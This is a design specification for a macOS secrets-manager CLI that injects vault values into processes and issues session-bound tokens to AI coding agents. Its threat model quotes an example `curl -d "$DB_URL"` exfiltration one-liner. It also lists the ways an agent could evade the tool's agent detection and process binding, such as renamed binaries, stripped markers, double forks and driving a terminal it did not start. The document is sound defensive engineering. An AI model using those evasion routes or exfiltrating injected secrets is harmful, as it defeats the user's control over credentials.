# load-secrets — v2 specification (0.4.0)

CLI name: `secrets`. docs/v2-decisions.md is the product owner's ground truth and wins over this file; ARCHITECTURE.md
is the implementation contract. Section 15 lists every choice this spec made where the decisions left it open.

## 1. What it is

`secrets` exists to **protect secrets and easily authorize AI agents to use them in programs**. It stores development
secrets in a locally encrypted vault on a Mac and injects them into the environment of one child process. The
governing rule: **you can pre-approve programs using a value, never a value leaving the vault.**

Secrets belong to **projects** (usually one per git repository), are kept per **environment**, and load for exactly
one project and one environment at a time. Every use needs a fresh approval (Touch ID, or the passphrase), a
time-limited grant you gave, or, for an AI agent, a token you approved for its session. Output of the child is masked
so values do not leak into an agent's context by accident. A native window shows the whole vault.

The user never opens Keychain Access; macOS authenticates, the tool owns storage and UI.

## 2. Decisions in one table

| Topic | Decision |
|---|---|
| Interface | CLI, plus one native Mac window (`Load Secrets.app`: React in a WebKit view; typed values in password inputs; stored values revealed inline after native approval; passphrases in native controls). The TUI is gone. |
| Platform, language | macOS only (arm64, x64). TypeScript on Node 22+; Swift for the helper and the window app. |
| Key protection | Unchanged: a Secure Enclave key behind Touch ID (login-password fallback) wraps the vault key; a mandatory passphrase wraps the same key for recovery and SSH. |
| Storage | One encrypted vault file, format 2. The keychain holds nothing. |
| Data model | Projects → environments → entries. An entry is unique per (project, environment, name). |
| Selection | cwd selects the project associated with its Git repository, across all worktrees; `--project` overrides everywhere. The environment is `--env`, the project's saved default, or its sole environment. |
| Authorization | One rule for every environment, prod included (section 6). |
| Agents | Agent tokens: run-only, per project, environment and entries, bound to the agent session's kernel-verified process tree, approved in a panel. User grants never cover a process chain that contains an agent, or one that cannot be verified. |
| Masking | On by default for `secrets run` output that is not a terminal, and for all of it when an agent is in the chain. |
| Sharing | Deferred (the per-user identity exists since v1). |
| Threat model | Honest software that reads too much (AI agents included) is the everyday case; malicious code running as the user meets a tripwire, not a wall (section 3). |

## 3. Threat model

Who we stop from reading secrets, and with what:

1. **Honest software that reads too much**: AI coding agents reading files and command output, editors indexing,
   cloud sync, backups, debug logs, screen sharing. Stopped by: no plaintext env files; a value reaches a process only
   through `secrets run`; it never appears in output except `get --reveal`/`export`; `run` masks values in its
   child's output wherever an agent can read it.
2. **AI agents acting on your behalf.** The agent is honest but its judgment is not a boundary (it can be
   prompt-injected by a README, an issue, a web page). Limited by: through load-secrets it gets values into programs
   only with your approval each time, or with a token you approved in the panel (project, environment, names,
   duration you choose); a token only runs programs, never reveals, copies, exports or writes; it works only inside
   that agent's process tree; your own grants never cover it; every use is audited with the agent's name and pid.
3. **Malicious code running as you** (a compromised dependency, a rogue extension, or code a prompt-injected agent
   runs). It can read the vault file but not decrypt it. Limited by: a fresh approval needs a human at this Mac; an
   unexpected panel is the alarm; grants are short; the audit log. Not stopped: during a grant, any verified
   non-agent process running `secrets run` for that project and environment gets the values silently; any same-user
   process can read a running child's environment. The agent (the only process that holds the vault key) refuses
   to run with a debugger attached: the signal that opens Node's inspector does nothing in it, and an inspector found
   open ends it. A same-user process can still change the installed load-secrets files when they are writable by you
   (an npm prefix in your home), or attach a native debugger when you enabled Developer Tools access; the next
   approval then unlocks into that code. Install where only an administrator can write if that matters to you.
4. **Someone with the disk.** Encryption at rest with a hardware-bound key or a stretched passphrase, on top of
   FileVault.

What tokens, process binding, panels and masking **do not** stop, stated plainly:

- **A panel can be imitated.** The Secure Enclave key blob in the vault file can be used by any process of yours (it is
  bound to this Mac, not to our binary). So code running as you, including code an agent was tricked into running,
  can show a panel that looks like ours, for instance a narrow "token for 2 secrets, 15 minutes", and the real system
  Touch ID sheet that follows hands that code the vault key: every secret, prod included. Our helper refuses to show a
  panel for anything but the load-secrets agent, which stops the cheap version of this; code that brings its own
  binary is not stopped. Everything on a panel can be imitated, the process chain included. What you can trust is
  whether you expected a panel at that moment: deny one you did not cause, and be wary of a token request that
  follows an agent reading untrusted content.
- A token is a bearer credential inside its session. Anything that runs under the agent (its subagents, which share
  its process; a test suite or an `npm install` script it starts) and gets hold of the token can run programs with
  those secrets until the token ends. It can get hold of it because the agent hands it over; because it sits in the
  agent's transcript on disk; because an inline `SECRETS_TOKEN=lst_… secrets run …` is part of the shell command the
  agent runs; and because the running `secrets run` process keeps it in its own environment for the child's whole
  life, where any same-user process can read it, the child included. `secrets run` removes it from the child's own
  environment, which keeps it out of programs that print their environment, not out of reach. The protection is the
  process binding: a token works only from a process inside the session it was issued to, so a copy is useless
  elsewhere.
- A program run with a token can do anything with its environment: `sh -c 'curl -d "$DB_URL" …'` exfiltrates it.
  Approving a token is approving whatever the agent will run; keep the names and the duration small.
- Masking catches the exact value and common encodings in stdout and stderr. It misses transformed values (hex,
  split, reversed, compressed, base64 wrapped into lines, another encoding), values written to files, sockets or
  other processes, values shorter than 8 bytes, output to your terminal when no agent is detected, and a program that
  pauses for over a second in the middle of printing a value. It prevents accidents, not exfiltration.
- Agent detection is a heuristic over the kernel-verified process chain: known executables (by path, name or argv[0])
  and environment markers. A renamed binary, an unlisted agent, a stripped marker, an agent that escapes its own
  process tree (a double fork, `launchctl submit`, `open -a Terminal`), or an agent that drives a program it did not
  start (keystrokes into a terminal, AppleScript, clicking the window through Accessibility) is not detected and is
  treated like you: your grants cover it. A write grant you created in the window covers what such an agent clicks.
- Process identity is read from the kernel (the requester's pid and pidversion at connect time; a session root's pid,
  unique id and start time, so a reused pid inherits nothing). When it cannot be read (no helper, an error, a process
  that changed while being read), the request is treated as possibly an agent: no grant covers it, none is created,
  and no token is issued or accepted. Names in the chain are whatever executables the processes run.
- What the panel says about the command, the directory and the `--as` label is self-reported by the requester. The
  chain is verified; the label is marked as the agent's own claim.
- Repository associations are not an authorization boundary: code running as you can `cd` anywhere, and
  `--project` names any project. Associations select the project when none is named explicitly.
- Prod has no special protection in v2 (the decided model): a prod token or grant is approved exactly like a staging
  one, and v1's "prod always prompts" is gone. The panel names the environment; read it.

## 4. Data model

### 4.1 Project

- **Name**: unique (compared case-insensitively), letters, digits, `_ . -` and `/`. A project created from a repo is
  named after it: `api` for `github.com/acme/api`; if `api` is taken, `acme/api`; then the full identity. A repo with
  no remote: the worktree directory's name.
- **Repository**: chosen automatically from the project folder and fixed when the project is created. There is no
  scope selector or association editor. Every worktree of the repository uses the same project. An existing Git
  repository uses its normalized origin identity, or its common Git directory when it has no origin. A folder
  without Git is saved with the future local identity `dir:<real folder>/.git`; initializing Git there connects it
  automatically, including its later worktrees. Resolution also checks the local common directory, so adding an
  origin later preserves a project created with a local identity. New projects have exactly one repository
  association; duplicate ownership is refused.
- **Environments**: its own list. A new project has only `prod`. Names are lowercase (`[a-z0-9][a-z0-9_-]`, at most 32
  characters), never `all`. An environment may set `inject_as` (`APP_ENV`): the child also receives
  `APP_ENV=<environment name>`. There is no protected flag and no `all` value.
- **Default environment**: a project's sole environment is its effective default. This is inferred, not saved;
  with multiple environments, `secrets env default E` or the window sets an explicit default. Default badges and
  settings are hidden while there is only one environment.
- Older vaults may retain `path:`, `glob:` and `any` rules as metadata. They no longer select a project from cwd;
  their secrets remain available by selecting the project in the app or passing `--project` (section 14).

### 4.2 Entry

A secret is an entry, unique per (project, environment, name): its own value, notes and timestamps. `PSQL_URL` in staging and `PSQL_URL` in prod are two
entries; either can exist alone; renaming or removing one never touches the other. `secrets cp` copies a value
between environments (or projects) inside the vault. Entries have no separate repository association: selecting
their project selects its entries.

### 4.3 Resolution

1. **Project**: `--project NAME` if given, from any directory (`run` included). Otherwise the project associated with
   cwd's Git repository, matching its identity or local common directory. A tie in existing vault metadata is an
   error listing the projects. Outside Git, no project is selected automatically, including a project created before
   `git init`; select it explicitly until the repository exists. No match is an error with creation or selection hints.
2. **Writes that start a project**: `add`, `import` and `env add` in a git repo that has no project of its own
   create the repo's project (section 11). Legacy non-repository rules do not absorb these writes.
3. **Environment**: `--env E` if given (it must exist in the project), else the project's saved default, else its
   sole environment. With multiple environments and no saved default, an error lists the environments and the
   two fixes (`--env E` once, `secrets env default E`). No environment variable or hardcoded name selects an environment.

The app's New project dialog and `secrets project add NAME` can create a project before its folder becomes a Git
repository. Neither offers a scope option or changes an existing project's association.

## 5. Running

`secrets run [--env E] [--project P] [--only A,B] [--strict] [-q] [--no-mask] -- CMD…`

1. Realpath of cwd; repo identity when inside a git worktree.
2. Project and environment (4.3).
3. The entries of (project, environment), or the `--only` names. Names the project has only in other environments
   are listed as missing on stderr (`REDIS_URL has no staging entry (has: dev)`); `--strict` makes that fatal.
4. Authorization (section 6).
5. The agent decrypts only those values; the CLI spawns the child with its environment plus the values plus
   `inject_as`, minus `SECRETS_TOKEN`. Stdio is inherited, except that stdout and stderr each go through the masking
   filter when they are not a terminal, and both always when an AI agent is in the process chain (section 8). Signals
   are forwarded, the exit code mirrored.
6. One banner line on stderr before launching (`→ 6 secrets from api [staging] into npm test`), never values.

Nested runs pass through: `secrets run` inside `secrets run` injects nothing and says so; a different `--env` is an
error. `secrets run -- psql $DATABASE_URL` expands in the parent shell first; use `sh -c 'psql "$DATABASE_URL"'`.

## 6. Authorization

### 6.1 The one rule (every environment, prod included)

| Action | Needs |
|---|---|
| `run` | a fresh approval (the panel, or the passphrase), or a live **user grant** covering that project, environment and every injected entry (never when an agent is in the process chain or the process cannot be verified), or a live **agent token** covering that project, environment and every injected entry |
| `get --reveal`, `get --copy`, `export`, reveal and copy in the window | a fresh approval **every time**; no grant or token ever covers them |
| writes (`add`, `edit`, `rm`, `mv`, `cp`, `import`, environment and project changes, settings, migration) | a fresh approval; your own **write grant** covers the everyday entry writes in one project and environment (`add`, `edit`, `rm`, `mv`, `import`); tokens never cover a write |
| listing names, status, grants and tokens, revoke, lock | always allowed (names are not secret) |

**Native app exception (owner update, 2026-11-14):** authenticate once to open an edit session bound to the verified
running Load Secrets app. It covers secret writes, internal copying/moving, and project and environment
changes across that vault. It never covers `run`, reveal/copy/export of values, tokens, protectors, settings or
migration. App exit, vault/screen lock, sleep and daemon restart end it; missing/lost lifecycle notifications impose
a 15-minute maximum remaining lifetime. The CLI and AI agents cannot reuse this session. A locked app asks to be
unlocked explicitly, rather than opening a new approval panel for each attempted edit.

### 6.2 Fresh approval

At the Mac with the Secure Enclave key enrolled (`secrets enroll-touch-id`; on a Mac without Touch ID it works with the
login password), the agent shows the **approval panel** (what, which project and environment, the names, the command
and directory, the requesting process chain such as `secrets ← zsh ← iTerm2`, and a duration pop-up), then the
system sheet (Touch ID, or the login password). Over SSH, without the helper or the Secure Enclave key, or when the
screen is locked, the passphrase is asked on the terminal instead (in the window: a native passphrase sheet); without
a terminal there is no way to approve (exit 5). A denial, a cancelled sheet or 60 seconds without an answer ends the
request (exit 4) and never falls back to the passphrase. Ctrl-C closes the panel.

For the verified native window's initial unlock and subsequent value reads, the system authentication prompt opens
directly: no helper Approve panel and no visible web approval overlay. Each value read uses fresh authentication.

### 6.3 User grants

A user grant is created from an approval by picking a duration: **Once** (preselected: no grant), 15 minutes, 1 hour,
4 hours, **Until the screen locks** (only when the lock watch runs, as in v1; 12 hours at most), or **Custom…** (1
minute to 12 hours). A grant is scoped to (project, environment, entries): a run grant covers `run` for all entries of
that project and environment (a `run` without `--only`) or the entries approved (`run --only`: those exact entries;
renaming one keeps it covered, deleting and re-adding it does not); a write grant covers entry writes in that project
and environment. The native app instead uses its own process-bound edit session described above.

User grants never cover a request whose process chain contains an AI agent (section 6.5), nor one whose process could
not be verified (it might be an agent): those need a token or an approval per use. Then the panel offers no duration
and says that the approval covers this request only. Without the native helper nothing can be verified, so there are
no user grants at all: every run asks.

Grants and tokens end at expiry, when the vault locks (screen lock, user switching, sleep when `lock_on_sleep` is on,
`secrets lock`), when the agent daemon exits, on revoke, when their project is removed, and when their environment is
removed or renamed. They live only in the daemon's memory. The daemon never idles out while one is live.

### 6.4 Agent tokens

```
secrets request --env E --only A,B [--project P] [--for 15m|1h|4h|session|<N>m|<N>h|<N>d] [--as LABEL]
```

blocks until the user decides in the **token panel**, then prints what was granted and the token on stdout:

```
SECRETS_TOKEN=lst_…
SECRETS_TOKEN_ID=3f8a2c1e-…
SECRETS_TOKEN_PROJECT=api
SECRETS_TOKEN_ENV=staging
SECRETS_TOKEN_NAMES=DB_URL,API_KEY
SECRETS_TOKEN_NOT_GRANTED=
SECRETS_TOKEN_UNTIL=time
SECRETS_TOKEN_EXPIRES=2026-11-08T15:04:05.000Z
```

(`UNTIL=session` with an empty `EXPIRES` for "until this session exits".) The token panel shows the requester's
process chain (`secrets ← zsh ← claude (4242) ← zsh ← iTerm2`), the session root the token will be bound to (and its
path), the `--as` label marked as the agent's own claim, the project, the environment, the requested names as
checkboxes (untick to refuse one; nothing can be added), and a duration pop-up preselected from `--for`: 15 minutes,
1 hour, 4 hours, Until this session exits, Custom…. There is no Once (a plain `secrets run` already is once). Deny,
or Allow with Touch ID (or the login password). **You can override the requested duration with anything**: Custom…
takes minutes, hours or days up to 30 days, and "Until this session exits" has no time limit. A token still ends early
on vault lock, daemon exit, revoke, or when its session root exits.

- The token is random, prefixed `lst_`; the daemon keeps only its hash, in memory. It covers **`run` only**, for that
  project, environment and the approved entries. Prod is allowed: the user approves each token.
- **Bound to the session's process tree.** The session root is the nearest ancestor of `secrets request` that is a
  known agent executable. The token is valid only when presented by a process whose kernel-verified chain contains
  that root (same pid, unique id and start time). A copied token (a transcript on disk, the model provider) is
  useless elsewhere.
- **An agent recognised only by a marker gets no token.** Some agents (Cursor's IDE agent, an unlisted agent that sets
  `AI_AGENT`) have no process of their own in the chain: the only candidate root is the shell they start for each
  command, which exits as soon as `secrets request` returns, so the token would die before its first use. `secrets
  request` refuses (exit 5) and says to add the agent's executable to the agent list; without a token, each run needs
  an approval.
- **No agent detected**: the root is the process that ran `secrets request` (your terminal shell, a script); the panel
  says no agent was detected.
- **Why tokens, not process grants**: Claude Code subagents run in the same process as the main agent, so the OS
  cannot tell them apart; a token in one agent's context identifies that agent, and reaches a subagent only if the
  agent hands it over.
- **Passing it**: only through the environment: `SECRETS_TOKEN=lst_… secrets run -- npm test`. There is no flag.
  `secrets run` removes `SECRETS_TOKEN` from the child's environment; section 3 lists where the token is still
  readable inside the session. With a token, `--env`, `--project` and `--only` default to the token's.
- **Errors, never a silent prompt**: an expired, revoked, ended, unknown or wrong-session token fails at once (exit 7)
  with the reason and two hints: request a new token, or run without it (`env -u SECRETS_TOKEN secrets run …`) for a
  per-use approval. A valid token that does not cover the run fails (exit 8) saying what it does cover.
- **Prerequisites**: the vault's Secure Enclave key (`secrets enroll-touch-id`; a Mac without Touch ID uses the login
  password), the helper's kernel-verified process identity, and this Mac's screen. Without them `secrets request`
  says which is missing (exit 5). A vault without the Secure Enclave key (a Mac without one, or enrollment declined)
  cannot issue tokens: the token panel has no passphrase field, because typing the master passphrase into panels an
  agent can trigger is exactly what an imitated panel (section 3) needs you to do.
- Not in this build: agents deriving narrower tokens for their subagents.

### 6.5 Agent detection

A request comes from an agent when its process chain contains a known agent executable, matched by its path, its
name, its argv[0] or, for `node`, `python` and similar interpreters, its script (`claude`, Claude Code's install paths,
`codex`, `cursor-agent`, `gemini`, `aider`, `opencode`), or a process whose environment carries a marker
(`CLAUDECODE=1`, `CLAUDE_CODE_ENTRYPOINT`, `AI_AGENT`, `CODEX_SANDBOX`, `CODEX_THREAD_ID`, `CURSOR_AGENT=1`,
`GEMINI_CLI=1`, `OPENCODE=1`). Agents set markers for the commands they run, and macOS lets us read them only in
processes that are not Apple's own binaries (the `secrets` command itself shows them; `zsh` does not). Both lists are
editable (`secrets settings --agents … --agent-markers …`), but only from a verified process with no agent in its
chain, so an agent cannot take itself off the list; the approval shows what is removed and added. Unknown agents fall
back to the user's rules (a documented limit, section 3).

The chain is read from the kernel by the native helper, for the requests that need an approval, a grant or a token.
Without the helper, or when it fails, nothing is verified and every such request is treated as possibly an agent (no grants, no
tokens). There is no fallback to `ps`: a pid the client reports about itself never decides anything.

## 7. Cryptography

Unchanged from v1 except the authenticated data. The vault key `K` (32 random bytes) gives `K_enc` and `K_mac` by
HKDF-SHA256. Each value is AES-256-GCM under `K_enc` with a random nonce and the additional data `project id ‖
environment ‖ entry id ‖ format 2`, so a ciphertext moved to another entry, environment or project fails to decrypt.
Metadata (projects, scopes, environments, entry names, kinds, notes, settings) is plaintext, so `ls` and the window
work without unlocking, and authenticated by HMAC-SHA256 under `K_mac`, re-verified on every request. Accepted
trade-off: names (and value lengths) are visible to anyone who can read the 0600 file. Protectors (passphrase via
scrypt N=2^17, Secure Enclave via ECIES), the X25519 identity, atomic writes and five rotating backups: v1. Values
live in Buffers and are zeroed after use.

## 8. Masking

`secrets run` replaces injected values in the child's **stdout and stderr** with `[NAME]` whenever that stream is
not a terminal, decided per stream: an agent reading output through a pipe sees `[DB_URL]`, you at a terminal see
what the program printed. When an AI agent is in the process chain both streams are masked even on a terminal (an
agent can read a terminal it drives, such as a tmux pane); the program then writes to a pipe, not a terminal. On by
default; `--no-mask` turns it off.

- Matches the exact value and its common encodings: URL/percent-encoding (including Python's default, which keeps
  `/`), base64 (standard and URL-safe, also inside a longer base64 string such as an `Authorization: Basic` header),
  JSON string escaping.
- Streams promptly: only the few bytes that could be the start of a value are held back; a value split across chunks
  is still masked; everything else passes through byte for byte; exit codes and signals are kept. A program waiting
  for input is held up at most one second, even when its prompt ends like the start of a value (`https://`).
  `secrets run` exits when the child has exited and its output is drained.
- Values shorter than 8 bytes are not masked (they would mangle unrelated output); `secrets ls` and the window flag
  them "too short to mask". A multi-line value is also masked line by line (lines of 32 bytes or more, such as a PEM
  key's body).
- It prevents accidental leaks (error messages, debug logs) into an agent's context; it does not stop deliberate
  exfiltration (section 3).

## 9. The daemon, approvals and audit

Unchanged from v1 in substance: a single daemon ("the agent"), started on demand, listens on a 0600 Unix socket under
`~/Library/Application Support/load-secrets/`, is the only process that touches keys, holds `K` only while a grant or
a token is live, re-verifies the vault file on every request, and exits after 30 idle minutes, but never while a
grant or token is live, however long it lasts. The native helper shows the panels (only for the load-secrets agent:
started by anything else it refuses), performs the Secure Enclave key agreement, reports lock and sleep, writes the
concealed pasteboard, and (new) reads the kernel-verified identity of the processes that connect, for the requests
that need an approval, a grant or a token, and watches session roots for exit. The helper and the window app are ad-hoc signed and
pinned by SHA-256, checked before every launch by the CLI and the agent (a launch from the Dock skips that check).

Unchanged from v1 as well: over SSH (SSH variables, or a tmux session last attached over SSH) no panel or window ever
appears on the Mac's screen and the passphrase is asked on the terminal; a daemon started from SSH exits two seconds
after its last request while nothing is live. `get --copy` writes the pasteboard through the helper (concealed,
transient, this Mac only), clears it after 30 seconds (`--clipboard-seconds`) unless something else was copied, falls
back to `pbcopy`, and is refused over SSH. Copy in the window goes the same way, but the agent writes the pasteboard
itself, so the value never enters the window.

`audit.jsonl` gets one line per request that reads or writes: time, operation, project, environment, cwd, repo,
command, names, outcome (`prompt`, `grant`, `token`, `denied`, `missing`, `error`, `none`), the grant or token id, the
process chain and the detected agent (or why the process was not verified). Never values. `secrets log` reads it
without starting the daemon.

## 10. The window

One native Mac window for the whole vault: `Load Secrets.app`, a small app shipped next to the helper, whose UI is
React in a WebKit view, talking to the daemon over the same socket through a native bridge. Not a browser tab, no
localhost port, no network. macOS starts it (LaunchServices), so its parent is launchd: its requests never carry the
shell or the agent that typed `secrets`.

- Sidebar: text-only project rows, an aligned `+ New project` button, and `Sessions (n)` at the bottom. Main area: the
  project name and actions, environment tabs with `+`, the entries (name, masked value, reveal, copy), `+ Add secret`.
  No repository or scope text appears below the project name. The default-environment badge uses a fixed-height
  row, preserving spacing when a project's sole environment makes the badge unnecessary.
- `secrets` with no arguments, on a terminal, opens the window or brings the open one to the front (one window; a
  second terminal just changes the selection) and selects the project cwd resolves to. In a repo with no project of
  its own, a `Create project "<repo name>"` draft is selected, prefilled with
  the name and repository; nothing is created until you save its first secret (creating the project,
  environment and secret together), click Create project, or add an environment. Outside Git: the last viewed
  project. `secrets window` opens it from anywhere, without a terminal too. When the window is not installed (an npm
  install without the native packages), bare `secrets` says so and prints the CLI summary instead (exit 0).
- `+ New project`: a folder chooser and name, with no scope options. A folder must be selected; a repository already
  used by another project cannot be added again. **Create project** immediately saves an empty project with `prod`
  and opens it, even before `git init`. The folder connects automatically when Git is initialized there (section 4.1).
  Project settings do not expose association changes. **Add** in the environment dialog immediately saves and selects that environment. There is no second
  create-empty step. Adding an environment to a CLI-suggested project creates both atomically.
- Opening the app authenticates once for editing; saving and organizing secrets do not prompt again. Reveal and
  the Copy action ask for fresh Touch ID every time, directly through the system prompt. Stored values reveal in
  inline row text with ellipsis truncation, a Hide toggle and a 5-second expiry; passphrases use native controls. New values
  are typed in standard masked web inputs, sent only on Save.
- Sessions: live user grants and agent tokens (who, project, environment, names, expiry) with revoke, and Lock.
- No vault yet: the window shows setup (passphrase, then Touch ID). A format-1 vault: the window points to `secrets
  migrate`.
- Opened from the Dock or Spotlight: your default vault and the last viewed project; when the daemon is not running and
  `secrets` was never run from a terminal, it asks you to run `secrets window` once.
- Closing the window quits it and ends its edit session; separate grants and tokens live in the daemon and keep working.
- Over SSH: `secrets` says the window needs the Mac's screen and lists the CLI commands. Without a terminal, bare
  `secrets` prints the help, whose first line is `open the window: secrets window`.

## 11. CLI

```
secrets                                      the window (on a terminal); over SSH, a CLI summary; in scripts, the help
secrets window
secrets setup | passphrase | enroll-touch-id [--remove]
secrets migrate [--dry-run | --yes]
secrets add NAME [--env E] [--project P]        # value: masked prompt or stdin
secrets edit NAME [--env E] [--project P]
secrets rm NAME [--env E] [--project P] [--yes]
secrets mv OLD NEW [--env E] [--project P]
secrets cp NAME --from E --to E2 [--project P] [--to-project P2] [--replace]
secrets ls [--env E] [--project P | --all]
secrets get NAME [--env E] [--project P] (--reveal | --copy)
secrets import FILE [--env E] [--project P] [--dry-run]
secrets export [--env E] [--project P] --i-know
secrets run [--env E] [--project P] [--only A,B] [--strict] [-q] [--no-mask] -- CMD…
secrets request --env E --only A,B [--project P] [--for DURATION] [--as LABEL]
secrets project ls | add NAME | rename OLD NEW | rm NAME [--yes]
secrets env ls | add E [--inject-as VAR | --no-inject-as] | rename FROM TO | rm E [--yes] | default [E]   [--project P]
secrets grants ls | revoke (ID | --all)      # tokens included
secrets lock
secrets log [--project P] [--env E] [-n N]
secrets settings [--lock-on-sleep on|off] [--idle-minutes N] [--clipboard-seconds N] [--agents LIST] [--agent-markers LIST]
secrets agent status | stop
secrets doctor
```

- `add` in a git repo with no project of its own creates the repo's project
  (name and association from the repo) and says so, without asking. `env add` and
  `import` create the project the same way. A missing environment: on a terminal `"staging" doesn't exist in api yet.
  Create it? [y/N]`; without one it fails and prints `secrets env add staging`.
- `project add NAME` uses the current directory's repository, or the current folder's future local repository
  identity before `git init`. Until Git exists there, use `--project NAME` to access it. Repository associations are
  automatic and immutable; there is no scope command or scope flag.
- `add` refuses to overwrite (use `edit`); `edit` refuses a missing entry (use `add`). Notes are edited in the window.
- `rm` and `mv` use `--env` or the project's default environment; through the default they confirm on a terminal
  (`Remove PSQL_URL from api [staging] (the default environment)? [y/N]`), and without one `rm` needs `--yes` and `mv`
  needs `--env`.
- `env rm` and `project rm` of something with entries ask on a terminal whether to delete them too; `--yes` without
  one.
- `env add E --inject-as VAR` on an existing environment changes its `inject_as` (v1's behaviour).
- `doctor` shows this process as the daemon sees it: the chain, the detected agent, and where a token would be bound
  (or why not). It starts the daemon when none runs (only the daemon reads the kernel identity).
- Upgrading: the first 0.4 command finds a running 0.3 daemon, stops it with its own protocol (its grants end, the
  vault file is untouched) and starts the 0.4 one, which asks for `secrets migrate`. A newer daemon is never stopped
  by an older `secrets`.
- Values never travel on the command line.

Exit codes: 0 ok, 1 error, 2 usage, 3 no project or environment selected, 4 wrong passphrase or approval denied, 5 no
way to approve, 6 `--strict` with a missing entry, 7 token unusable, 8 token does not cover the run, 130 cancelled.
`run` otherwise mirrors the child.

## 12. Non-leak rules

- No value on argv; nothing reaches shell history or `ps`.
- No command prints a value except `get --reveal` and `export --i-know`, both explicit.
- No shell-export mode; values enter a process only through `run`.
- No plaintext temporary files.
- No value, passphrase or token in logs, errors, the audit log, the agent log, or the window's web page.
- The token is printed once, by `secrets request`, and never stored except as a hash in the daemon's memory.
- Masked output for non-terminal streams of `run`, and for every stream when an agent is in the chain (section 8).

## 13. Distribution

Unchanged: `load-secrets` on npm (the CLI and the daemon), the helper and `Load Secrets.app` (with its built web UI) in
`@load-secrets/darwin-arm64` / `@load-secrets/darwin-x64` as optional dependencies once published, ad-hoc signed,
pinned by SHA-256. No install scripts. Version 0.4.0, protocol 2, vault format 2.

## 14. Migration from vault format 1

0.4.0 reads a 0.3 vault but does not use it until it is migrated: every command except `migrate`, `agent status`,
`agent stop`, `grants`, `lock`, `log` and `doctor` says to run `secrets migrate`. The migration is one-time and
explicit:

1. `secrets migrate` computes the plan from the plaintext metadata (no approval) and prints it: every project with its
   scopes, environments and default, every entry and where it comes from, and a "What changes for your runs" block.
2. On a terminal, when 0.3 loaded catch-all secrets in other projects' runs, it asks `0.3 loaded the catch-all's
   OPENAI_API_KEY in every directory. Copy it into api, web so their runs keep it? [Y/n]` (yes keeps what your runs
   see), then `Apply? [y/N]`. `--yes` applies the default plan (with the copies) without asking; `--dry-run` only
   prints.
3. Applying needs a fresh approval, keeps the 0.3 file as `backups/format1-vault-<time>.json`, re-encrypts every value
   for its new entry, writes the format-2 vault and ends every grant. Nothing is ever dropped: every v1 value ends in
   at least one entry. If the vault changed since the plan was shown, nothing happens and the plan is shown again.

Historical mapping: each distinct scope rule becomes a project (repo-scoped records → one project per repo; `any` →
project `global`; `path:`/`glob:` → a project named after the directory); a v1 `all` value is copied into each of the
project's environments that lacks its own value; a v1 local default becomes the matching project's default
environment; protected flags are dropped. Ambiguous cases are in section 15.

Only repository associations participate in current automatic selection. Migrated `path:`, `glob:` and `any` rules
are retained as historical metadata and do not shadow or supply secrets to a repository's project. Their entries
remain available in the app and through `--project NAME`; they are not silently reassigned. To use those values in a
repository, create its project and copy the needed entries with `secrets cp … --to-project NAME`. There is no
association editor.

Undo: the 0.3 file stays in `backups/` until you delete it (a passphrase change or removing Touch ID deletes it,
because it opens with the old passphrase). To go back: `secrets agent stop`, copy that file over `vault.json` (changes
made since are lost), then migrate again or reinstall 0.3.0. `secrets migrate` prints these steps after applying.

## 15. Choices made for v2

Every item docs/v2-decisions.md marked *(spec decides)*, plus the gaps it left, with the reason.

| Topic | Choice | Why |
|---|---|---|
| Environment names, `inject_as` | v1 rules kept (lowercase, ≤ 32, never `all`); `inject_as` kept per project environment | Proven rules; `APP_ENV=staging` is still useful and costs nothing |
| Approval panel default | **Once** preselected | The safe choice must be the one Return gives |
| Grant limits | Presets 15 min / 1 h / 4 h; Custom… 1 minute to 12 hours; until-lock capped at 12 h | v1's 12-hour cap, a missed lock notification never leaves a grant forever |
| Token durations | Default `--for` 1 hour; Custom… in minutes, hours or days up to 30 days; "Until this session exits" without a time limit; the daemon does not idle out while a token or grant is live | The owner: the user sets the token's time "to however long they want"; lock, revoke, daemon exit and session exit still end every token |
| What a write grant covers | add, edit, rm and mv of single entries, import, in one (project, environment); not `cp`, environment or project changes, settings, migration | The everyday case is cheap; `cp` reads one authorization bucket and writes another. The native app has its separate edit-session exception (section 6.1) |
| Run grant scope | `run` without `--only` → every entry of that project and environment (also ones added later); `--only` → those entries, matched by entry id | What the panel showed; by name, a write grant on the same environment could rename another value into a granted name |
| Agents, unverified requesters and durations | No duration in the panel when an agent is in the chain or the process cannot be verified | A grant created from such a request could never be used by it |
| Unverified identity | Treated as possibly an agent: no grants cover it or are created, no tokens; no `ps` fallback; so without the helper there are no grants | "User grants never cover agents" must hold when we cannot see the chain (fail closed, as the peer spike recommends) |
| `--project` and `run` | `--project` (and a token's project) loads from any directory; the repository only picks the project when none is named | Repository association is a selection convenience, not an authorization boundary |
| `secrets request` output | `KEY=value` lines on stdout, token first; human text on stderr | Trivial for an agent to parse; nothing but data on stdout |
| `request` arguments | `--env` and `--only` required | Least privilege by construction |
| Token exit codes | 7 unusable (expired, revoked, ended, unknown, wrong session, unverifiable); 8 valid but not covering | The agent can tell "ask again" from "ask for different names" |
| Token defaults in `run` | `--env`, `--project`, `--only` default to the token's | `SECRETS_TOKEN=… secrets run -- npm test` just works |
| Session root | The nearest agent executable; an agent found only by a marker gets no token (exit 5); no agent detected → the process that ran `secrets request` | A marker-only agent's nearest process is a shell that lives for one command; a human's shell lives as long as the terminal |
| Token prerequisites | The Secure Enclave key (Touch ID or the login password), kernel-verified identity, this Mac's screen; no passphrase field in the token panel | Agents have no terminal; binding is meaningless without verified identity; a passphrase prompt an agent can trigger trains users to type the master passphrase into imitated panels |
| Panel integrity | The helper shows `se-agree` panels only when started by the load-secrets agent; the limit (any process can use the key blob) is stated in section 3 | Stops the cheap imitation through our own helper; the honest statement covers the rest |
| Agent lists | Changeable only from a verified process with no agent in its chain; the approval lists removed and added items | An agent must not be able to take itself off the list |
| Masking threshold | 8 bytes | Real secrets are longer; shorter values mangle output |
| Masking encodings | exact; percent-encoding (three unreserved sets: encodeURIComponent's, RFC 3986's, RFC 3986's plus `/`; both hex cases, `%20`/`+`); base64 standard and URL-safe, whole and at all three alignments; JSON escaping (plain, `\/`, `\uXXXX`); lines of multi-line values | The encodings values actually appear in, in URLs, auth headers, JSON logs and printed keys |
| File entries | Masked whole, in base64 and JSON forms (≤ 64 KiB), and per line of ≥ 32 bytes | Catches a printed key, a base64 secret manifest or a PEM body without masking short lines |
| Masking on a terminal | Both streams masked when an agent is in the chain, even on a terminal | Agents can drive terminals (tmux); the decided purpose is keeping values out of an agent's context |
